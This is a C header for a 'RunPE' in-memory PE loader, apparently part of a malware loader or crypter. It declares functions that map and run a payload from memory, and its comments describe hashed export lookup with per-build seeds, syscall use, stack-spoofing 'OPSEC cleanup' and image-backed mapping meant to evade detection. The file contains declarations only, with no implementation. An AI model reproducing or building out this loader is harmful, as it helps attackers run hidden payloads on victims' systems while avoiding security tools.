#ifndef RUNPE_H
#define RUNPE_H

#include <Windows.h>

#ifdef __cplusplus
extern "C" {
#endif

/*
 * Maps and executes a PE from memory in the current process.
 *
 * peFileSize  — size of the decompressed PE image in pPeFile; all header/section
 *               geometry is bounds-checked against it before any dereference.
 * exportHash  — Djb2 hash of the DLL export to invoke after DllMain, seeded with exportSeed.
 *               Pass 0 to skip export invocation (always ignored for EXE payloads).
 * exportSeed  — per-build seed for Djb2 (key_salt[0] from .rsrc); eliminates FIXED_DJB2_SEED.
 * pExportArg  — null-terminated string passed to the export function, or NULL.
 * PreExecuteCb — called after all syscalls complete, just before handing over to the payload.
 *                Use for OPSEC cleanup (e.g., StackSpoof_Cleanup).
 * opsecFlags  — metadata flag DWORD; OPSEC_FLAG_SHOW_CONSOLE turns the CUI console
 *               window visible and rebinds stdin/stdout/stderr to it.
 * pPreMappedBase — optional MEM_IMAGE view (ModuleImage_Map) to map the payload
 *               into instead of allocating private RX; NULL = private allocation.
 */
DWORD RunPE(BYTE* pPeFile, DWORD peFileSize, DWORD exportHash, DWORD exportSeed, LPCSTR pExportArg, void (*PreExecuteCb)(void), DWORD opsecFlags, PVOID pPreMappedBase);

/* Creates (or reuses) the console for CUI payloads and applies OPSEC_FLAG_SHOW_CONSOLE.
 * Must be called before any payload DLL is loaded — see RunPE.c for why. */
void  RunPE_SetupConsole(DWORD opsecFlags);

#ifdef __cplusplus
}
#endif

#endif /* RUNPE_H */
